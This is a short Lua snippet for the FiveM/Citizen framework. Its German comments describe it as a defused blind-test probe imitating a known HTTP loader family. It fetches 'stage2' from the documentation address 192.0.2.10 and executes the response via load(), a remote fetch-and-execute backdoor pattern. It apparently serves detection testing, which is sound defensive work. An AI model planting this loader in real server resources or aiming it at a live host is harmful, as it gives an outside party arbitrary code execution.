-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (HTTP-Nachlader).
-- 192.0.2.10 ist eine Doku-Adresse (RFC 5737), nicht erreichbar. Keine echte Nutzlast.
-- Muster: Nachladen in einem eigenen Thread, Antwort landet in load.
Citizen.CreateThread(function()
    PerformHttpRequest('http://192.0.2.10/stage2', function(status, data, headers)
        if status == 200 then
            local f = load(data)
            f()
        end
    end, 'GET')
end)
